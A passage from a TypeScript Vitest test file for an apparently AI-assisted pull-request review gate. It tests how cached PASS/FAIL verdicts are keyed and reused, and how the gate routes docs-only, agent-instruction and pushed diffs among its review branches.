    secondOpinion: vi.fn(async () => ({ verdict: 'PASS' as const, text: 'looks fine\nVERDICT: PASS' })),
    reviewSet: async () => ({ ok: true, profiles: [], fromLabels: [], reasons: [] }),
    resolveProfile: async (name: string) => ({ ok: true as const, profile: { agent: name, instructions: `be a ${name}` } }),
    stripExport: async () => {},
    publishReport: async () => {},
    profileReview: vi.fn(async () => ({ verdict: 'PASS' as const, text: 'VERDICT: PASS' })),
    headTree: async () => TREE_A,
    prClaim: async () => CLAIM,
    ...over,
  })

  it('records a fresh PASS exactly once', async () => {
    const cache = fakeCache()
    const v = await runReviewCi(deps({ cacheFor: () => cache }))
    expect(v.ok).toBe(true)
    expect(cache.recordCalls).toBe(1)
  })

  it('re-publishes a cached PASS for an identical diff instead of invoking the engine again', async () => {
    const diff = 'diff --git a/x b/x\n+hello\n'
    const cache = fakeCache({
      key: { pr: '42', diffHash: diffHash(diff), headTree: TREE_A, claimDigest: CLAIM_DIGEST },
      verdict: { verdict: 'PASS', text: 'VERDICT: PASS (cached)' },
    })
    const secondOpinion = vi.fn(async () => ({ verdict: 'PASS' as const, text: 'VERDICT: PASS' }))
    const v = await runReviewCi(deps({ cacheFor: () => cache, prDiff: vi.fn(async () => diff), secondOpinion }))
    expect(v.ok).toBe(true)
    expect(secondOpinion).not.toHaveBeenCalled()
  })

  // A no-op rebase changes the head SHA but not the tree — the cache must
  // still hit (#1987 was exactly this). Proven by feeding the SAME tree
  // through two calls with a DIFFERENT ctx.headSha, rather than trusting
  // that the key is not the sha by reading the implementation.
  it('hits the cache across two different head SHAs, given the identical tree', async () => {
    const diff = 'diff --git a/x b/x\n+hello\n'
    const cache = fakeCache()
    const secondOpinion = vi.fn(async () => ({ verdict: 'PASS' as const, text: 'VERDICT: PASS' }))
    await runReviewCi(deps({ cacheFor: () => cache, prDiff: vi.fn(async () => diff), secondOpinion, ctx: ctx() }))
    expect(secondOpinion).toHaveBeenCalledTimes(1)
    await runReviewCi(deps({
      cacheFor: () => cache, prDiff: vi.fn(async () => diff), secondOpinion,
      ctx: { ...ctx(), headSha: 'a-totally-different-rebased-head-sha' },
    }))
    expect(secondOpinion).toHaveBeenCalledTimes(1)
  })

  // #2014, the break-it case: #1975 rebased onto a newer `main` kept its
  // diff byte-for-byte and moved to a different tree, and the diff-keyed
  // cache re-published the old tree's PASS. The same diff on a NEW tree is
  // different code and must be reviewed again.
  it('does NOT hit across two different trees, even given the identical diff (#2014)', async () => {
    const diff = 'diff --git a/x b/x\n+hello\n'
    const cache = fakeCache()
    const secondOpinion = vi.fn(async () => ({ verdict: 'PASS' as const, text: 'VERDICT: PASS' }))
    await runReviewCi(deps({ cacheFor: () => cache, prDiff: vi.fn(async () => diff), secondOpinion, headTree: async () => TREE_A }))
    await runReviewCi(deps({
      cacheFor: () => cache, prDiff: vi.fn(async () => diff), secondOpinion, headTree: async () => TREE_B,
      ctx: { ...ctx(), headSha: 'e29ed4be950b89143ebe7e510e227a9d05a07e6b' },
    }))
    expect(secondOpinion, 'a new tree must be judged afresh, whatever its diff text').toHaveBeenCalledTimes(2)
  })

  // No tree, no key: an unreadable tree must never be looked up under a
  // guess, and a verdict formed without one must never be recorded.
  for (const [label, headTree] of [
    ['is not wired', undefined],
    ['throws', async () => { throw new Error('bad object') }],
    ['is not a tree id', async () => 'not-a-tree'],
  ] as const) {
    it(`neither reads nor writes the cache when the head tree ${label}`, async () => {
      const lookup = vi.fn(async () => ({ verdict: 'PASS' as const, text: 'VERDICT: PASS (cached)' }))
      const record = vi.fn(async () => {})
      const secondOpinion = vi.fn(async () => ({ verdict: 'PASS' as const, text: 'VERDICT: PASS' }))
      const v = await runReviewCi(deps({ cacheFor: () => ({ lookup, record }), secondOpinion, headTree }))
      expect(v.ok).toBe(true)
      expect(lookup).not.toHaveBeenCalled()
      expect(record).not.toHaveBeenCalled()
      expect(secondOpinion).toHaveBeenCalledTimes(1)
    })
  }

  // #1158: a SUBSTANTIVE FAIL is reused, and this is the measured reason —
  // 60 Fleet Review runs in one 12-hour window, 10 on one failing PR and 8
  // on another, each re-reviewing an unchanged diff after a branch-freshness
  // rebase to reach the identical conclusion. The head tree is what gates
  // it: the moment the author pushes anything, the cache is bypassed.
  it('reuses a substantive FAIL for an unchanged diff, instead of re-spending a review to reach the same answer', async () => {
    const diff = 'diff --git a/x b/x\n+bad\n'
    const cache = fakeCache()
    const failing = vi.fn(async () => ({ verdict: 'FAIL' as const, text: 'VERDICT: FAIL — leaks a key' }))
    const first = await runReviewCi(deps({ cacheFor: () => cache, prDiff: vi.fn(async () => diff), secondOpinion: failing }))
    expect(first.ok).toBe(false)
    expect(cache.recordCalls).toBe(1)

    const second = await runReviewCi(deps({ cacheFor: () => cache, prDiff: vi.fn(async () => diff), secondOpinion: failing }))
    expect(second.ok).toBe(false)
    expect(second.summary).toContain('leaks a key')
    expect(failing, 'the unchanged diff must not be reviewed a second time').toHaveBeenCalledTimes(1)
  })

  it('reviews again once the tree changes — the cache is keyed on content, not on the PR', async () => {
    const cache = fakeCache()
    const failing = vi.fn(async () => ({ verdict: 'FAIL' as const, text: 'VERDICT: FAIL — leaks a key' }))
    await runReviewCi(deps({ cacheFor: () => cache, prDiff: vi.fn(async () => 'v1'), secondOpinion: failing }))
    await runReviewCi(deps({ cacheFor: () => cache, prDiff: vi.fn(async () => 'v2 (a fix)'), secondOpinion: failing, headTree: async () => TREE_B }))
    expect(failing).toHaveBeenCalledTimes(2)
  })

  // #2336, the three checks the issue names, in order, on ONE tree. #2332 was
  // FAILed for a body claiming 36 keys where its diff delivered 35; its body
  // was corrected with the tree deliberately untouched; and the re-request
  // replayed the cached FAIL in 23 seconds with no new verdict, because the
  // cache was keyed on the tree alone. The reviewer below judges exactly
  // what the real one did — the diff is fine, the description is not — so
  // the property under test is the cache's, not a model's.
  describe('a verdict covers the (tree, description) it judged — a body-only fix is re-judged (#2336)', () => {
    const MISDESCRIBED = { title: 'feat(i18n): land 36 strings', body: 'Adds 36 keys, including `voice.overLimitMessage`.' }
    const CORRECTED = { title: 'feat(i18n): land 35 strings', body: 'Adds 35 keys. `voice.overLimitMessage` was dropped.' }
    const descriptionJudge = () => vi.fn(async (input: { claim?: { body: string } | undefined }) =>
      input.claim?.body.includes('36 keys') === true
        ? { verdict: 'FAIL' as const, text: 'VERDICT: FAIL — the PR claims 36 keys but delivers 35' }
        : { verdict: 'PASS' as const, text: 'VERDICT: PASS — 35 keys, as described' })

    it('FAILs a misdescribed diff, re-judges the corrected body on the SAME tree, and replays when nothing changed', async () => {
      const cache = fakeCache()
      const reviewer = descriptionJudge()
      const publishReport = vi.fn(async () => {})
      let claim = MISDESCRIBED
      const request = () => runReviewCi(deps({
        cacheFor: () => cache, secondOpinion: reviewer, publishReport, prClaim: async () => claim,
        headTree: async () => TREE_A,
      }))

      // 1. Correct diff, misdescribing body → a real FAIL.
      const misdescribed = await request()
      expect(misdescribed.ok).toBe(false)
      expect(misdescribed.result).toBe('fail')
      expect(reviewer).toHaveBeenCalledTimes(1)
      expect(cache.recordCalls).toBe(1)

      // 2. ONLY the body changes — the tree is TREE_A both times — and the
      //    re-request is a fresh judgement: the reviewer runs again, a new
      //    verdict is recorded, and the report it publishes is the new one,
      //    not the replayed FAIL.
      claim = CORRECTED
      const corrected = await request()
      expect(corrected.result, 'a body-only fix replayed the cached FAIL — the #2332 deadlock').toBe('pass')
      expect(reviewer).toHaveBeenCalledTimes(2)
      expect(cache.recordCalls).toBe(2)
      expect(publishReport).toHaveBeenLastCalledWith([expect.objectContaining({ verdict: 'PASS', body: expect.not.stringContaining('(cached)') })])

      // 3. Nothing changes → the cache still serves it. Re-judging here would
      //    be caching disabled, not fixed, on a gate with ONE runner.
      const untouched = await request()
      expect(untouched.result, 'an untouched re-request re-judged — the cache is off, not keyed').toBe('cache-pass')
      expect(reviewer).toHaveBeenCalledTimes(2)
      expect(cache.recordCalls).toBe(2)
    })

    it('replays the FAIL while the misdescription stands — correcting the body is what clears it', async () => {
      const cache = fakeCache()
      const reviewer = descriptionJudge()
      const request = () => runReviewCi(deps({ cacheFor: () => cache, secondOpinion: reviewer, prClaim: async () => MISDESCRIBED }))
      await request()
      const again = await request()
      expect(again.result).toBe('cache-fail')
      expect(again.summary).toContain('36 keys but delivers 35')
      expect(reviewer).toHaveBeenCalledTimes(1)
    })

    // The digest is of what the reviewer is SHOWN (`renderClaim`): an edit
    // it cannot see cannot have changed its verdict, so it must still hit.
    it('an edit invisible to the reviewer — whitespace a title collapses, a trailing newline — still hits', async () => {
      const cache = fakeCache()
      const reviewer = descriptionJudge()
      let claim = CORRECTED
      const request = () => runReviewCi(deps({ cacheFor: () => cache, secondOpinion: reviewer, prClaim: async () => claim }))
      await request()
      claim = { title: `  ${CORRECTED.title.replace(' ', '\n  ')}  `, body: `${CORRECTED.body}\n\n` }
      expect((await request()).result).toBe('cache-pass')
      expect(reviewer).toHaveBeenCalledTimes(1)
    })

    // No claim, no key — exactly as for the tree. A verdict formed against
    // "this PR stated no claim" must never be served for one that did.
    for (const [label, prClaim] of [
      ['is not wired', undefined],
      ['returns nothing', async () => undefined],
      ['throws', async () => { throw new Error('gh exploded') }],
    ] as const) {
      it(`neither reads nor writes the cache when the PR description ${label}`, async () => {
        const lookup = vi.fn(async () => ({ verdict: 'PASS' as const, text: 'VERDICT: PASS (cached)' }))
        const record = vi.fn(async () => {})
        const secondOpinion = vi.fn(async () => ({ verdict: 'PASS' as const, text: 'VERDICT: PASS' }))
        const v = await runReviewCi(deps({ cacheFor: () => ({ lookup, record }), secondOpinion, prClaim }))
        expect(v.result).toBe('pass')
        expect(lookup).not.toHaveBeenCalled()
        expect(record).not.toHaveBeenCalled()
        expect(secondOpinion).toHaveBeenCalledTimes(1)
      })
    }

    // The key must describe the very text the reviewers were shown: one read,
    // before the lookup, handed to every reviewer.
    it('reads the PR description ONCE, and every reviewer is shown that same read', async () => {
      const prClaim = vi.fn(async () => CORRECTED)
      const secondOpinion = vi.fn(async () => ({ verdict: 'PASS' as const, text: 'VERDICT: PASS' }))
      await runReviewCi(deps({ cacheFor: () => fakeCache(), secondOpinion, prClaim }))
      expect(prClaim).toHaveBeenCalledTimes(1)
      expect(secondOpinion).toHaveBeenCalledWith(expect.objectContaining({ claim: CORRECTED }))
    })
  })

  // The line that must never be fudged: an UNREADABLE is not a verdict. A
  // bad model id, an outage or exhausted quota pinned to a diff hash would
  // hold the PR red until someone pushed a commit, for a reason that had
  // already gone away — far worse than the waste caching FAILs saves.
  it('NEVER caches an infrastructure failure — an UNREADABLE is retried every time', async () => {
    const cache = fakeCache()
    const unreadable = vi.fn(async () => ({
      verdict: 'UNREADABLE' as const, text: 'quota exhausted', failureKind: 'engine-unavailable' as const,
    }))
    const first = await runReviewCi(deps({ cacheFor: () => cache, secondOpinion: unreadable }))
    expect(first.ok).toBe(false)
    expect(cache.recordCalls).toBe(0)
    await runReviewCi(deps({ cacheFor: () => cache, secondOpinion: unreadable }))
    expect(unreadable).toHaveBeenCalledTimes(2)
  })

  // One UNREADABLE poisons the whole record, not only its own reviewer's:
  // the set's composed verdict is not a judgement of the diff if part of it
  // never ran.
  it('records nothing when ONE member of the set is UNREADABLE, even though another gave a real FAIL', async () => {
    const cache = fakeCache()
    const v = await runReviewCi(deps({
      cacheFor: () => cache,
      reviewSet: async () => ({ ok: true, profiles: ['crypto-security-reviewer'], fromLabels: [], reasons: [] }),
      secondOpinion: async () => ({ verdict: 'FAIL', text: 'VERDICT: FAIL — real finding' }),
      profileReview: async () => ({ verdict: 'UNREADABLE', text: 'engine died', failureKind: 'engine-unavailable' }),
    }))
    expect(v.ok).toBe(false)
    expect(cache.recordCalls).toBe(0)
  })

  // "If the lookup errors, run the engine (fail safe)." A cache whose lookup
  // throws must never be mistaken for a cache that found nothing AND must
  // never be mistaken for a cache that found a PASS — the only safe
  // direction is to run the engine, exactly like a real miss.
  it('runs the engine when the cache lookup throws, rather than failing the job or assuming a pass', async () => {
    const cache: ReviewCache = {
      lookup: vi.fn(async () => { throw new Error('artifacts API rate limited') }),
      record: vi.fn(async () => {}),
    }
    const secondOpinion = vi.fn(async () => ({ verdict: 'PASS' as const, text: 'VERDICT: PASS' }))
    const v = await runReviewCi(deps({ cacheFor: () => cache, secondOpinion }))
    expect(v.ok).toBe(true)
    expect(secondOpinion).toHaveBeenCalledTimes(1)
  })

  // A cache record failure must not un-pass a review the engine already
  // passed — recording is a courtesy to the NEXT run, not a gate on this one.
  it('still returns the fresh PASS even when recording it fails', async () => {
    const cache: ReviewCache = {
      lookup: vi.fn(async () => undefined),
      record: vi.fn(async () => { throw new Error('disk full') }),
    }
    const v = await runReviewCi(deps({ cacheFor: () => cache }))
    expect(v.ok).toBe(true)
  })

  // No `cache` at all (the default before this existed, and any call site
  // that never heard of one) must behave exactly as it always did: review
  // every time, no lookup, no record.
  it('behaves exactly as before when no cache is wired in at all', async () => {
    const secondOpinion = vi.fn(async () => ({ verdict: 'PASS' as const, text: 'VERDICT: PASS' }))
    const v = await runReviewCi(deps({ secondOpinion }))
    expect(v.ok).toBe(true)
    expect(secondOpinion).toHaveBeenCalledTimes(1)
  })
})

/**
 * `decideReviewGate` is what `fleet-review.yml`'s "Decide whether to run the
 * review engine" step calls — the runtime logic behind the three branches
 * the file header (and the YAML rails above) describe. Those YAML rails pin
 * the WIRING (which steps key off `outcome == 'run-engine'`, that no
 * job-level `if:` exists); these pin the DECISION ITSELF — the same
 * bootstrap-order split as the CLI: `review-gate` (#851) needs this decision
 * on the base ref before `fleet-review.yml` (#848) can call it — so a
 * mutation that keeps the wiring intact but flips the logic — e.g.
 * concluding `run-engine` when `requested` is false, or `not-requested` when
 * a cache hit exists — still fails a test, even before any workflow YAML
 * exists to call it. Mirrors the `fakeCache` pattern from the "reviews
 * exactly once per diff" rail above, deliberately not shared with it: that
 * suite exercises `runReviewCi`'s full pipeline (verify, secondOpinion,
 * recording); this one exercises only the preflight decision, with no
 * `verify`/`secondOpinion` in sight — a passing test here cannot be mistaken
 * for a passing review.
 */
describe('rail: decideReviewGate enforces the four fleet/review branches (cache-hit / low-tier / not-requested / run-engine)', () => {
  const ctx = (): CiContext => ({
    branch: 'fleet/ios/123', repoDir: '/base', headDir: '/tmp/head',
    baseSha: 'base111', headSha: 'head222', pr: '42',
  })

  // The head tree every gate call below reads — the cache KEY (#2014).
  const TREE = 'f3655875dd861eb24ebf01708a07f4caa0995b43'
  const gateTree = async (): Promise<string> => TREE
  const gateClaim = async (): Promise<typeof CLAIM> => CLAIM

  function fakeCache(seed?: { key: ReviewCacheKey; verdict: CachedVerdict }): ReviewCache {
    // Keyed exactly as the real one is (`cacheArtifactName`): PR + tree + claim.
    const store = new Map<string, CachedVerdict>()
    if (seed !== undefined) store.set(`${seed.key.pr}:${seed.key.headTree}:${seed.key.claimDigest}`, seed.verdict)
    return {
      async lookup(key: ReviewCacheKey) { return store.get(`${key.pr}:${key.headTree}:${key.claimDigest}`) },
      async record() { /* decideReviewGate never records — only runReviewCi does */ },
    }
  }

  const diff = 'diff --git a/x b/x\n+hello\n'
  // No `-reviewer` label and no crypto content — every branch below sees
  // the ordinary review set (the general reviewer alone), so the review-set
  // branch ahead of them never fires. `decideReviewSet`'s own fail-closed
  // behaviour is tested directly in specialist.test.ts.
  const generalOnly = async (): Promise<ReviewSetDecision> => ({ ok: true, profiles: [], fromLabels: [], reasons: [] })
  // A Tier 2 (default — not docs, not an instructions/tooling path) file, so
  // every pre-existing test below reaches the SAME cache-hit/not-requested/
  // run-engine branch it always has — the tier check must never change their
  // outcome, only add a new branch ahead of them.
  const tier2Files = async (): Promise<string[]> => ['x']

  // #2336, at the gate step — which is where #2332's 23-second replay was
  // decided. A review request after a body-only correction must reach the
  // engine; the same request with nothing changed must stay a cache hit.
  describe('the claim half of the key (#2336)', () => {
    const corrected = { ...CLAIM, body: `${CLAIM.body} Corrected: it changes one thing, not two.` }
    const failed = () => fakeCache({
      key: { pr: '42', diffHash: diffHash(diff), headTree: TREE, claimDigest: CLAIM_DIGEST },
      verdict: { verdict: 'FAIL', text: 'VERDICT: FAIL (cached) — the description misstates the diff' },
    })
    const gate = (cache: ReviewCache, prClaim: (() => Promise<typeof CLAIM | undefined>) | undefined) => decideReviewGate({
      ctx: ctx(), headTree: gateTree, prClaim, prDiff: async () => diff, changedFiles: tier2Files, cacheFor: () => cache,
      requested: true, republishOnly: false, reviewSet: generalOnly, log: () => {},
    })

    it('a review request after ONLY the body changed is run-engine, not the cached FAIL', async () => {
      const outcome = await gate(failed(), async () => corrected)
      expect(outcome.kind, 'a body-only fix replayed the cached FAIL — the #2332 deadlock').toBe('run-engine')
      expect(outcome.cacheKey.headTree).toBe(TREE)
      expect(outcome.cacheKey.claimDigest).toBe(claimDigest(corrected))
    })

    it('the same request with nothing changed still serves the cache', async () => {
      const outcome = await gate(failed(), gateClaim)
      expect(outcome.kind).toBe('cache-hit')
    })

    it('an unreadable description is no key at all — never a cache hit', async () => {
      for (const prClaim of [undefined, async () => undefined, async () => { throw new Error('gh exploded') }]) {
        const outcome = await gate(failed(), prClaim)
        expect(outcome.kind).toBe('run-engine')
        expect(outcome.cacheKey.claimDigest).toBeUndefined()
      }
    })
  })

  // Branch (a): a cache hit concludes `cache-hit` regardless of whether this
  // event was the `review` label — an unrelated label event on an
  // already-reviewed diff must reuse the verdict, never fall through to
  // `not-requested` or `run-engine`. Proven with `requested: false`, the
  // harder of the two cases: a mutation that checked `requested` BEFORE the
  // cache would send this down the `not-requested` branch instead of
  // reusing the cached PASS.
  it('concludes cache-hit when a prior PASS exists, even when this event did not request a review', async () => {
    const cache = fakeCache({
      key: { pr: '42', diffHash: diffHash(diff), headTree: TREE, claimDigest: CLAIM_DIGEST },
      verdict: { verdict: 'PASS', text: 'VERDICT: PASS (cached)' },
    })
    const outcome = await decideReviewGate({
      ctx: ctx(), headTree: gateTree, prClaim: gateClaim, prDiff: async () => diff, changedFiles: tier2Files, cacheFor: () => cache, requested: false, republishOnly: false, reviewSet: generalOnly, log: () => {},
    })
    expect(outcome.kind).toBe('cache-hit')
  })

  // Branch (c): a cache miss on an event that did NOT request a review
  // fails closed — the exact regression this whole PR exists to prevent.
  it('concludes not-requested on a cache miss when this event did not request a review', async () => {
    const cache = fakeCache()
    const outcome = await decideReviewGate({
      ctx: ctx(), headTree: gateTree, prClaim: gateClaim, prDiff: async () => diff, changedFiles: tier2Files, cacheFor: () => cache, requested: false, republishOnly: false, reviewSet: generalOnly, log: () => {},
    })
    expect(outcome.kind).toBe('not-requested')
  })

  // Branch (b): a cache miss on an event that DID request a review (the
  // `review` label, or workflow_dispatch) proceeds to the engine.
  it('concludes run-engine on a cache miss when this event requested a review', async () => {
    const cache = fakeCache()
    const outcome = await decideReviewGate({
      ctx: ctx(), headTree: gateTree, prClaim: gateClaim, prDiff: async () => diff, changedFiles: tier2Files, cacheFor: () => cache, requested: true, republishOnly: false, reviewSet: generalOnly, log: () => {},
    })
    expect(outcome.kind).toBe('run-engine')
  })

  // Same fail-safe direction as `runReviewCi`'s own cache lookup: a lookup
  // that THROWS must never be mistaken for a hit, and must never crash the
  // step — it degrades to a miss, which then still respects `requested`.
  it('treats a throwing cache lookup as a miss, never a hit and never a crash', async () => {
    const cache: ReviewCache = {
      lookup: async () => { throw new Error('artifacts API rate limited') },
      record: async () => {},
    }
    const requestedOutcome = await decideReviewGate({
      ctx: ctx(), headTree: gateTree, prClaim: gateClaim, prDiff: async () => diff, changedFiles: tier2Files, cacheFor: () => cache, requested: true, republishOnly: false, reviewSet: generalOnly, log: () => {},
    })
    expect(requestedOutcome.kind).toBe('run-engine')

    const unrequestedOutcome = await decideReviewGate({
      ctx: ctx(), headTree: gateTree, prClaim: gateClaim, prDiff: async () => diff, changedFiles: tier2Files, cacheFor: () => cache, requested: false, republishOnly: false, reviewSet: generalOnly, log: () => {},
    })
    expect(unrequestedOutcome.kind).toBe('not-requested')
  })

  // The cache key is diff-content-based, matching `runReviewCi`'s own — a
  // hit for PR #42's diff must never leak into a decision for PR #7's
  // identical diff text.
  it('never cross-publishes a cache hit between two different PRs with the identical diff', async () => {
    const cache = fakeCache({
      key: { pr: '42', diffHash: diffHash(diff), headTree: TREE, claimDigest: CLAIM_DIGEST },
      verdict: { verdict: 'PASS', text: 'VERDICT: PASS (cached)' },
    })
    const outcome = await decideReviewGate({
      ctx: { ...ctx(), pr: '7' }, headTree: gateTree, prClaim: gateClaim, prDiff: async () => diff, changedFiles: tier2Files, cacheFor: () => cache, requested: false, republishOnly: false, reviewSet: generalOnly, log: () => {},
    })
    expect(outcome.kind).toBe('not-requested')
  })

  // Branch (b') — the new one, ordered after cache-hit and before
  // not-requested/run-engine (impact tiers, orchestrator rule 2026-09-19): a
  // diff with no cached PASS whose every changed file is Tier 0 (docs) or
  // Tier 1 (instructions/tooling) concludes `low-tier`, never `not-requested`
  // — proven with `requested: false`, the harder case: a mutation that
  // checked `requested` BEFORE the tier would send a docs-only, unlabeled PR
  // down `not-requested` instead of letting it conclude on its own.
  it('concludes low-tier for a docs-only diff, even when this event did not request a review', async () => {
    const cache = fakeCache()
    const outcome = await decideReviewGate({
      ctx: ctx(), headTree: gateTree, prClaim: gateClaim, prDiff: async () => diff, changedFiles: async () => ['docs/epics/EP01-foo.md'],
      cacheFor: () => cache, requested: false, republishOnly: false, reviewSet: generalOnly, log: () => {},
    })
    expect(outcome.kind).toBe('low-tier')
    if (outcome.kind === 'low-tier') {
      expect(outcome.tier).toBe(0)
      expect(outcome.reasons.join(' ')).toMatch(/docs\/epics\/EP01-foo\.md/)
    }
  })

  it('concludes low-tier for a verified-inert-data-only diff (Tier 1)', async () => {
    const cache = fakeCache()
    const outcome = await decideReviewGate({
      ctx: ctx(), headTree: gateTree, prClaim: gateClaim, prDiff: async () => diff, changedFiles: async () => ['.editorconfig'],
      cacheFor: () => cache, requested: false, republishOnly: false, reviewSet: generalOnly, log: () => {},
    })
    expect(outcome.kind).toBe('low-tier')
    if (outcome.kind === 'low-tier') expect(outcome.tier).toBe(1)
  })

  // PR #870's SECOND fix, pinned at the decision-gate level (not just in
  // impact.test.ts's unit tests on `tierFor` directly): `eslint.config.js`
  // used to be a `TIER1_PATHS` member, which meant it concluded `low-tier`
  // here with ZERO CODEOWNERS coverage (verified against the tracked
  // `CODEOWNERS` file) — a lint CI step `import()`s and executes this file,
  // so a diff touching only it could disable the lint gate with no review
  // of any kind. It must now fall through to Tier 2 like any other
  // unmatched path, and reach `run-engine` once requested — never
  // `low-tier`, proven the same way the `.claude/agents/` regression above
  // is proven.
  it('a diff touching eslint.config.js never concludes low-tier — lint/format config can alter what a gate enforces', async () => {
    const cache = fakeCache()
    const outcome = await decideReviewGate({
      ctx: ctx(), headTree: gateTree, prClaim: gateClaim, prDiff: async () => diff, changedFiles: async () => ['eslint.config.js'],
      cacheFor: () => cache, requested: true, republishOnly: false, reviewSet: generalOnly, log: () => {},
    })
    expect(outcome.kind).toBe('run-engine')
  })

  // PR #870's own fix, pinned at the decision-gate level (not just in
  // impact.test.ts's unit tests on `tierFor` directly): a diff touching
  // `.claude/agents/` — or any other agent-instruction path — must NEVER
  // conclude `low-tier`. Proven with `requested: false`, the case that
  // would previously have produced an unattended, no-review pass: before
  // the fix this concluded `low-tier` (tier 1); after the fix it must
  // fall through to `not-requested` — a red, fail-closed check, exactly
  // like any other Tier 2 diff nobody has labeled `review` yet.
  it('a diff touching .claude/agents/ never concludes low-tier — it is Tier 2, unconditionally', async () => {
    const cache = fakeCache()
    const outcome = await decideReviewGate({
      ctx: ctx(), headTree: gateTree, prClaim: gateClaim, prDiff: async () => diff, changedFiles: async () => ['.claude/agents/backend-supervisor.md'],
      cacheFor: () => cache, requested: false, republishOnly: false, reviewSet: generalOnly, log: () => {},
    })
    expect(outcome.kind).toBe('not-requested')
  })

  // Same property, proven for the other three paths the PR #870 finding
  // named explicitly: `.claude/skills/`, `docs/superpowers/specs/`, and a
  // bare `CLAUDE.md` outside `.claude/`. Each must reach the engine once
  // requested — never conclude low-tier regardless of the label.
  it.each([
    '.claude/skills/fleet-review-and-merge/SKILL.md',
    'docs/superpowers/specs/2026-09-19-impact-tiers-addendum.md',
    'CLAUDE.md',
  ])('a diff touching %s reaches run-engine once requested — never low-tier', async (f) => {
    const cache = fakeCache()
    const outcome = await decideReviewGate({
      ctx: ctx(), headTree: gateTree, prClaim: gateClaim, prDiff: async () => diff, changedFiles: async () => [f],
      cacheFor: () => cache, requested: true, republishOnly: false, reviewSet: generalOnly, log: () => {},
    })
    expect(outcome.kind).toBe('run-engine')
  })

  // low-tier fires even when the event DID request a review: a Tier 0/1 diff
  // never needs the engine regardless of the label, so `requested: true`
  // must not somehow route it to `run-engine`.
  it('concludes low-tier for a docs-only diff even when this event DID request a review', async () => {
    const cache = fakeCache()
    const outcome = await decideReviewGate({
      ctx: ctx(), headTree: gateTree, prClaim: gateClaim, prDiff: async () => diff, changedFiles: async () => ['docs/epics/EP01-foo.md'],
      cacheFor: () => cache, requested: true, republishOnly: false, reviewSet: generalOnly, log: () => {},
    })
    expect(outcome.kind).toBe('low-tier')
  })

  // A cached PASS still wins over a docs-only tier, matching the documented
  // order ("after the cached-PASS check, before the label check") — proves
  // `low-tier` is the SECOND check, not the first.
  it('a cache hit is still checked before the tier — cache-hit wins over an otherwise low-tier diff', async () => {
    const cache = fakeCache({
      key: { pr: '42', diffHash: diffHash(diff), headTree: TREE, claimDigest: CLAIM_DIGEST },
      verdict: { verdict: 'PASS', text: 'VERDICT: PASS (cached)' },
    })
    const outcome = await decideReviewGate({
      ctx: ctx(), headTree: gateTree, prClaim: gateClaim, prDiff: async () => diff, changedFiles: async () => ['docs/epics/EP01-foo.md'],
      cacheFor: () => cache, requested: false, republishOnly: false, reviewSet: generalOnly, log: () => {},
    })
    expect(outcome.kind).toBe('cache-hit')
  })

  // A diff spanning tiers takes the HIGHEST tier it touches — a single Tier 2
  // file alongside a pile of docs must still reach the engine (or
  // not-requested), never `low-tier`.
  it('a mixed diff with even one Tier 2 file never concludes low-tier', async () => {
    const cache = fakeCache()
    const outcome = await decideReviewGate({
      ctx: ctx(), headTree: gateTree, prClaim: gateClaim, prDiff: async () => diff,
      changedFiles: async () => ['docs/epics/EP01-foo.md', 'packages/crypto/src/lib.rs'],
      cacheFor: () => cache, requested: true, republishOnly: false, reviewSet: generalOnly, log: () => {},
    })
    expect(outcome.kind).toBe('run-engine')
  })

  // ── #1284: the republish arm ───────────────────────────────────────────
  //
  // `fleet-review.yml` now also triggers on `pull_request: synchronize`, so
  // that a rebase — which moves the head SHA and strands the earned verdict
  // on the old one — gets the required `fleet/review` context back on the
  // new head without a human removing and re-adding the reviewer.
  //
  // The whole safety of that trigger is this: such an event may REPUBLISH a
  // verdict, and may never START one. The rails below are the enforcement.
  // They deliberately pass `requested: true` — the case a mutation would
  // reach — so that deleting `deps.republishOnly ||` from the gate's
  // not-requested branch (which is exactly the mutation that reopens the
  // every-push quota burn #812 fixed) fails here rather than in production.

  it('a push with an unchanged diff republishes the cached PASS — the whole point of the trigger', async () => {
    const cache = fakeCache({
      key: { pr: '42', diffHash: diffHash(diff), headTree: TREE, claimDigest: CLAIM_DIGEST },
      verdict: { verdict: 'PASS', text: 'VERDICT: PASS (cached)' },
    })
    const outcome = await decideReviewGate({
      ctx: ctx(), headTree: gateTree, prClaim: gateClaim, prDiff: async () => diff, changedFiles: tier2Files,
      cacheFor: () => cache, requested: false, republishOnly: true, reviewSet: generalOnly, log: () => {},
    })
    expect(outcome.kind).toBe('cache-hit')
  })

  it('a push with an unchanged diff republishes a cached FAIL too — republishing is not synthesising a green', async () => {
    const cache = fakeCache({
      key: { pr: '42', diffHash: diffHash(diff), headTree: TREE, claimDigest: CLAIM_DIGEST },
      verdict: { verdict: 'FAIL', text: 'VERDICT: FAIL — unsafe unwrap' },
    })
    const outcome = await decideReviewGate({
      ctx: ctx(), headTree: gateTree, prClaim: gateClaim, prDiff: async () => diff, changedFiles: tier2Files,
      cacheFor: () => cache, requested: false, republishOnly: true, reviewSet: generalOnly, log: () => {},
    })
    expect(outcome.kind).toBe('cache-hit')
    if (outcome.kind !== 'cache-hit') throw new Error('unreachable')
    expect(outcome.verdict.verdict).toBe('FAIL')
  })

  // The load-bearing one. A push that CHANGED the tree has nothing cached,
  // and must never spend a model call — no matter what `requested` says.
  // Without the `republishOnly` guard in the gate this returns
  // `run-engine`, which is one model review per push on every open PR. Nor
  // may it conclude green (#2014): a FAIL is carried forward, and a PASS —
  // earned on another tree — is `tree-changed`, a no-verdict red.
  const earned = { verdict: 'PASS' as const, headSha: 'earned9', runUrl: 'https://example/run/9', text: 'VERDICT: PASS (earlier tree)' }
  for (const [label, last, kind] of [
    ['a PASS was earned', { kind: 'found', earned }, 'tree-changed'],
    ['a FAIL was earned', { kind: 'found', earned: { ...earned, verdict: 'FAIL' } }, 'carried'],
    ['nothing was ever earned', { kind: 'none', runsSearched: 3 }, 'unreviewed'],
    ['the history is unreadable', { kind: 'unreadable', reason: 'api down' }, 'carry-unreadable'],
  ] as const) {
    it(`a push that changed the tree never reaches run-engine, even when requested is true — ${label}`, async () => {
      const cache = fakeCache()
      const outcome = await decideReviewGate({
        ctx: ctx(), headTree: gateTree, prClaim: gateClaim, prDiff: async () => diff, changedFiles: tier2Files,
        cacheFor: () => cache, requested: true, republishOnly: true, reviewSet: generalOnly, log: () => {},
        lastVerdict: async () => last,
      })
      expect(outcome.kind).toBe(kind)
      if ((outcome.kind === 'carried' || outcome.kind === 'tree-changed') && last.kind === 'found') expect(outcome.earned).toEqual(last.earned)
    })
  }

  it('a push with no last-verdict lookup wired fails closed — never "nothing was earned", which is green', async () => {
